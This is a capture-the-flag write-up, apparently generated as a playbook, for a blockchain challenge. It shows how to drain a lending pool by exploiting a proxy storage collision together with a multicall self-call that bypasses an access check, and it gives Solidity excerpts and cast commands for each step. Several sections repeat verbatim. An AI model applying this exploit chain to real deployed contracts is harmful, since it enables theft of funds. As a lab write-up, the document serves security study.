# The Timekeeper's Paradox

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5A447A7D41B32863`
> Repository: hax1ng/compfest-ctf-2026
> Original path: blockchain/the-timekeepers-paradox/README.md
> Source: https://github.com/hax1ng/compfest-ctf-2026/blob/aa0743c843bd72a77c79b2bfd77c1d32521d75bb/blockchain/the-timekeepers-paradox/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

The Timekeeper Protocol governs a DeFi ecosystem — a governance token, a price oracle, an upgradeable proxy, and a lending pool. The lending pool holds 50 ETH. You've been given a small allocation of governance tokens. Can you find the paradox in time? We're handed a five-contract DeFi system and a simple win condition: drain every last wei of ETH from the lending pool. We start with 10,000 TKG governance tokens. The pool holds 50 ETH and is backed by an oracle-driven collateral system. The governance contract has a 7-day timelock and a 51% quorum we can never reach with only 1% of the token supply. Sounds locked down. It is not.

## Concept

Reproduce the documented solution for The Timekeeper's Paradox and recover the flag.

## Objective

Reproduce the documented solution for The Timekeeper's Paradox and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 4/4 snippets parsed; none executed.

## Indicators

- Initial Analysis
- Bug 1: Proxy Storage Collision
- Bug 1: Proxy Storage Collision (command 2)
- Bug 2: `multicall` Self-Call Escalates `msg.sender

## Tools

python

## Phases

### analysis: Initial Analysis

The five contracts and their roles: Setup.sol confirms the initial state: Oracle initialized at 1000 * 1e18 (1000 TKG per ETH — the "normal" price) Lending pool funded with 50 ETH Player receives 10,000 TKG via an unrestricted mint() call The win condition is blunt: The governance path is a dead end by design — we hold 1% of supply and quorum is 51%. The interesting attack surface is the proxy and how the lending pool reads prices from it.

Documented artifact:
function isSolved() external view returns (bool) {
    return address(lending).balance == 0;
}

### analysis: Bug 1: Proxy Storage Collision

To understand this, we need to understand delegatecall. A normal contract call runs another contract's code in *that contract's* storage context. A delegatecall runs another contract's code in *the caller's* storage context. This is how upgradeable proxies work: the proxy holds state, the implementation holds logic. TimekeeperProxy uses delegatecall in its fallback to forward calls to the oracle: When the lending pool calls getLatestPrice() on the proxy address, the oracle's code executes — but

Documented artifact:
let result := delegatecall(gas(), impl, 0, calldatasize(), 0, 0)

**Expected:** slot 0: admin
slot 1: implementation
slot 2: pendingAdmin        ← admin change mechanism
...
slot 0: admin
slot 1: reporter
slot 2: latestPrice         ← the exchange rate

### analysis: Bug 1: Proxy Storage Collision (command 2)

To understand this, we need to understand delegatecall. A normal contract call runs another contract's code in *that contract's* storage context. A delegatecall runs another contract's code in *the caller's* storage context. This is how upgradeable proxies work: the proxy holds state, the implementation holds logic. TimekeeperProxy uses delegatecall in its fallback to forward calls to the oracle: When the lending pool calls getLatestPrice() on the proxy address, the oracle's code executes — but

Documented artifact:
// TimekeeperOracle.sol
function getLatestPrice() external view returns (uint256) {
    return latestPrice;  // reads proxy's slot 2 = pendingAdmin
}

**Expected:** slot 0: admin
slot 1: implementation
slot 2: pendingAdmin        ← admin change mechanism
...
slot 0: admin
slot 1: reporter
slot 2: latestPrice         ← the exchange rate

### privilege_escalation: Bug 2: `multicall` Self-Call Escalates `msg.sender`

Changing pendingAdmin looks impossible at first glance: An externally owned account (EOA) can't normally make msg.sender equal to the proxy's own address. But the proxy also exposes this: The critical line is address(this).call(data[i]). When our wallet calls multicall, our wallet is the outer msg.sender. But multicall then makes a new external call *from the proxy* back to itself. Inside that nested call, msg.sender is the proxy's own address. The "Only self" check passes.

Documented artifact:
function setPendingAdmin(address _pendingAdmin) external {
    require(msg.sender == address(this), "Only self");
    pendingAdmin = _pendingAdmin;
}

### privilege_escalation: Bug 2: `multicall` Self-Call Escalates `msg.sender` (command 2)

Changing pendingAdmin looks impossible at first glance: An externally owned account (EOA) can't normally make msg.sender equal to the proxy's own address. But the proxy also exposes this: The critical line is address(this).call(data[i]). When our wallet calls multicall, our wallet is the outer msg.sender. But multicall then makes a new external call *from the proxy* back to itself. Inside that nested call, msg.sender is the proxy's own address. The "Only self" check passes.

Documented artifact:
function multicall(bytes[] calldata data) external returns (bytes[] memory results) {
    results = new bytes[](data.length);
    for (uint256 i = 0; i < data.length; i++) {
        (bool success, bytes memory result) = address(this).call(data[i]);
        require(success, "Multicall: call failed");
        results[i] = result;
    }
}

### analysis: The Math: Why `price = 1` Drains Everything

The lending pool uses this formula when we try to borrow ETH against TKG collateral: At the intended price of 1000 * 1e18, borrowing 50 ETH would require an enormous TKG deposit. At price = 1: To borrow 50 ETH (50e18 wei), we need: That's 75 base units of TKG — since TKG has 18 decimal places, this is 0.000000000000000075 TKG. We hold 10,000 whole TKG. We have this covered by about 13 orders of magnitude.

Documented artifact:
collateralValueInETH = (pos.tokenCollateral * 1e18) / price;
maxBorrow = (collateralValueInETH * RATIO_PRECISION) / COLLATERAL_RATIO;
// = (collateralValueInETH * 100) / 150

### analysis: The Math: Why `price = 1` Drains Everything (command 2)

The lending pool uses this formula when we try to borrow ETH against TKG collateral: At the intended price of 1000 * 1e18, borrowing 50 ETH would require an enormous TKG deposit. At price = 1: To borrow 50 ETH (50e18 wei), we need: That's 75 base units of TKG — since TKG has 18 decimal places, this is 0.000000000000000075 TKG. We hold 10,000 whole TKG. We have this covered by about 13 orders of magnitude.

Documented artifact:
collateralValueInETH = (tokenCollateral * 1e18) / 1
maxBorrow = (tokenCollateral * 1e18 * 100) / 150

### analysis: The Math: Why `price = 1` Drains Everything (command 3)

The lending pool uses this formula when we try to borrow ETH against TKG collateral: At the intended price of 1000 * 1e18, borrowing 50 ETH would require an enormous TKG deposit. At price = 1: To borrow 50 ETH (50e18 wei), we need: That's 75 base units of TKG — since TKG has 18 decimal places, this is 0.000000000000000075 TKG. We hold 10,000 whole TKG. We have this covered by about 13 orders of magnitude.

Documented artifact:
tokenCollateral >= ceil(50e18 * 150 / (100 * 1e18)) = 75

### analysis: Step 1: Corrupt the Oracle Price via `multicall`

We encode a call to setPendingAdmin(address(1)) and pass it inside multicall. The proxy calls itself, msg.sender becomes the proxy's address, the "Only self" check passes, and storage slot 2 is written with 1. After this, any call to getLatestPrice() routed through the proxy returns 1. We deliberately do *not* call acceptAdmin() — that function zero-clears pendingAdmin, which would reset the price to 0 and break the borrow check.

```bash
INNER=$(cast calldata 'setPendingAdmin(address)' \
    0x0000000000000000000000000000000000000001)

cast send "$PROXY" 'multicall(bytes[])' "[$INNER]" \
    --private-key "$PRIVATE_KEY" --rpc-url "$RPC_URL"
```

**Expected:** returns 1.

### lateral_movement: Step 2: Deposit the Minimum Collateral

solve.sh computes the required collateral dynamically from the live pool balance, using ceiling division to avoid off-by-one errors: Then:

```python
# embedded in solve.sh
b = int(sys.argv[1])          # pool balance in wei
d = 100 * 10**18
collateral = (b * 150 + d - 1) // d   # = 75 for a 50 ETH pool
```

### lateral_movement: Step 2: Deposit the Minimum Collateral (command 2)

solve.sh computes the required collateral dynamically from the live pool balance, using ceiling division to avoid off-by-one errors: Then:

```bash
cast send "$TOKEN" 'approve(address,uint256)' "$LENDING" "$COLLATERAL" \
    --private-key "$PRIVATE_KEY" --rpc-url "$RPC_URL"

cast send "$LENDING" 'depositToken(uint256)' "$COLLATERAL" \
    --private-key "$PRIVATE_KEY" --rpc-url "$RPC_URL"
```

### analysis: Step 3: Borrow All 50 ETH

The lending pool asks the proxy for the price, gets 1, runs the collateral math, determines we have more than enough, and sends us 50 ETH.

```bash
cast send "$LENDING" 'borrowETH(uint256)' "$POOL_BALANCE" \
    --private-key "$PRIVATE_KEY" --rpc-url "$RPC_URL"
```

## Lessons Learned

- EIP-1967: Standard Proxy Storage Slots
- OpenZeppelin: Writing Upgradeable Contracts
- Trail of Bits: Contract Upgrade Anti-patterns

## Source

- Repository: `hax1ng/compfest-ctf-2026`
- Path: `blockchain/the-timekeepers-paradox/README.md`
- Commit: `aa0743c843bd72a77c79b2bfd77c1d32521d75bb`
- URL: https://github.com/hax1ng/compfest-ctf-2026/blob/aa0743c843bd72a77c79b2bfd77c1d32521d75bb/blockchain/the-timekeepers-paradox/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
